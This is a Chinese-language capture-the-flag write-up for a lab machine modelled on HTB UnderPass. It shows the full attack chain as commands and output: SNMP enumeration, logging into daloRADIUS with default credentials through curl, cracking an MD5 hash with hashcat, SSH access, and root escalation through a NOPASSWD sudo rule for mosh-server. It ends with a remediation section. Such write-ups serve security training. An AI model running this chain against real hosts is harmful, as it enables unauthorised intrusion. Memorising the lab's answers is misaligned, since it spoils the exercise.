# Operations Terminal — Writeup

## 1. 从靶机初始状态开始

本题从一台全新启动的靶机开始，不预设已有 Linux 账户或 SSH 会话。以下命令在 AttackBox 攻击沙箱中执行：

~~~bash
$ TARGET_IP=10.10.10.10
$ nmap -sC -sV -p 22,80 "$TARGET_IP"
$ nmap -sU -sV -p 161 "$TARGET_IP"
~~~

SNMP 服务开放后，读取系统信息：

~~~bash
$ snmpwalk -v2c -c public "$TARGET_IP" 1.3.6.1.2.1.1
SNMPv2-MIB::sysName.0 = STRING: UnDerPass.internal is the only daloRADIUS server in the basin!
~~~

这条信息指向 daloRADIUS。HTTP 首页使用 Apache 默认页面，因此需要结合 SNMP 提供的线索继续调查应用目录：

~~~bash
$ TARGET="http://$TARGET_IP"
$ curl -i "$TARGET/daloradius/"
HTTP/1.1 403 Forbidden
$ BASE="$TARGET/daloradius/app/operators"
$ curl -i "$BASE/login.php"
HTTP/1.1 200 OK
~~~

Operator 登录页面显示 daloRADIUS 2.2 beta。

## 2. 获取业务账户凭据

当前镜像固定使用上游 daloRADIUS 2.2 beta 的数据库初始化 SQL。该版本的 Operator 表包含默认账户 \`administrator / radius\`。使用浏览器登录，或通过 curl 保留 Session Cookie 并提交表单：

~~~bash
$ curl -sS -c cookies.txt "$BASE/login.php" -o login.html
$ TOKEN=$(grep -oP 'name="csrf_token" type="hidden" value="\K[^"]+' login.html)
$ curl -sS -b cookies.txt -c cookies.txt -L \
    --data-urlencode "operator_user=administrator" \
    --data-urlencode "operator_pass=radius" \
    --data-urlencode "csrf_token=$TOKEN" \
    --data-urlencode "location=default" \
    "$BASE/dologin.php" -o dashboard.html
$ grep -o "daloRADIUS" dashboard.html | head
daloRADIUS
~~~

查看 RADIUS 用户列表，找到服务账户对应的凭据摘要：

~~~bash
$ curl -sS -b cookies.txt "$BASE/mng-list-all.php" -o users.html
$ grep -oE '.{0,120}svcMosh.{0,300}' users.html
~~~

关键记录：

~~~text
svcMosh
412DD4759978ACFCC81DEAB01B382403
~~~

该值是 MD5 摘要，不是明文口令。将其保存并离线恢复：

~~~bash
$ printf '%s\n' '412DD4759978ACFCC81DEAB01B382403' > svcMosh.hash
$ hashcat -m 0 -a 0 svcMosh.hash /usr/share/wordlists/rockyou.txt
~~~

Hashcat 使用 raw MD5 模式，恢复的口令为：

~~~text
412DD4759978ACFCC81DEAB01B382403:underwaterfriends
~~~

## 3. 建立 SSH 立足点

使用正确大小写的账户名登录：

~~~bash
$ ssh "svcMosh@$TARGET_IP"
svcMosh@10.10.10.10's password: underwaterfriends
$ id -un
svcMosh
~~~

现在已经获得目标上的普通用户 Shell。接下来检查该账户的 sudo 授权：

~~~bash
$ sudo -l
Matching Defaults entries for svcMosh on localhost:
    env_reset, mail_badpass, secure_path=..., use_pty

User svcMosh may run the following commands on localhost:
    (ALL) NOPASSWD: /usr/bin/mosh-server
~~~

这里的关键是被授权的程序路径：\`/usr/bin/mosh-server\`。Mosh（Mobile Shell）由服务端和客户端组成。服务端启动后会输出 UDP 端口与会话密钥，客户端使用这些信息建立终端连接。

## 4. 通过 sudo 启动 root Mosh 服务端

在目标机的 \`svcMosh\` SSH Shell 中运行：

~~~bash
$ sudo /usr/bin/mosh-server new -p 60002
MOSH CONNECT 60002 <MOSH_KEY>
~~~

服务端由 sudo 以 root 身份启动。记录输出中的会话密钥。当前 TTP 镜像将服务端端口固定为 UDP 60002，便于容器环境验证；原题使用动态分配的高位 UDP 端口。

## 5. 使用 Mosh 客户端连接

回到 AttackBox 攻击沙箱的另一个终端，设置刚才取得的会话密钥并连接：

~~~bash
$ MOSH_KEY='<MOSH_KEY>' mosh-client "$TARGET_IP" 60002
~~~

连接成功后会得到一个交互式终端。验证当前身份：

~~~bash
root@underpass:~# id
uid=0(root) gid=0(root) groups=0(root)
~~~

读取 Root Flag：

~~~bash
root@underpass:~# cat /root/root.txt
TTP{...}
~~~

输出中的 \`TTP{...}\` 是当前实例 Root Flag 的占位符。提交本次靶机实际返回的完整值。

## 6. 为什么这条提权链成立

sudoers 允许普通用户免密运行 \`/usr/bin/mosh-server\`，而没有将其限制为普通用户身份。Mosh 服务端会以调用它的有效身份启动终端会话；因此，当它通过 sudo 以 root 身份启动时，后续 Mosh 客户端连接得到的也是 root 终端。

Mosh 的终端数据使用 UDP 传输。客户端不仅需要目标地址和端口，还需要服务端输出的会话密钥，并通过环境变量 \`MOSH_KEY\` 提供给 \`mosh-client\`。只启动服务端而不使用正确的密钥和 UDP 连接，不能完成终端登录。

修复时应删除该 sudo 授权，或仅允许一个经过严格限制的非特权服务操作；不应让普通用户能够通过 sudo 启动 root 交互式远程终端。

## 当前镜像与原题的差异

当前镜像使用 Ubuntu 22.04、OpenSSH 和真实 Mosh 1.3 系列程序。daloRADIUS 2.2 beta 源码固定在提交 \`2777cb880aa738d0efcc6d4c0b1d6483cdcede6a\`。为了在容器网络中稳定执行自动化验收，当前镜像将 Mosh UDP 端口固定为 60002；原题由 Mosh 服务端动态分配高位 UDP 端口。

## 参考资料

- 0xdf, [HTB: UnderPass](https://0xdf.gitlab.io/2025/05/10/htb-underpass.html)：从 SNMP 和 daloRADIUS 发现凭据，到 SSH 与 Mosh root 会话的完整原题路径。
- [Mosh — the mobile shell](https://mosh.org/)
- [sudoers(5)](https://man7.org/linux/man-pages/man5/sudoers.5.html)
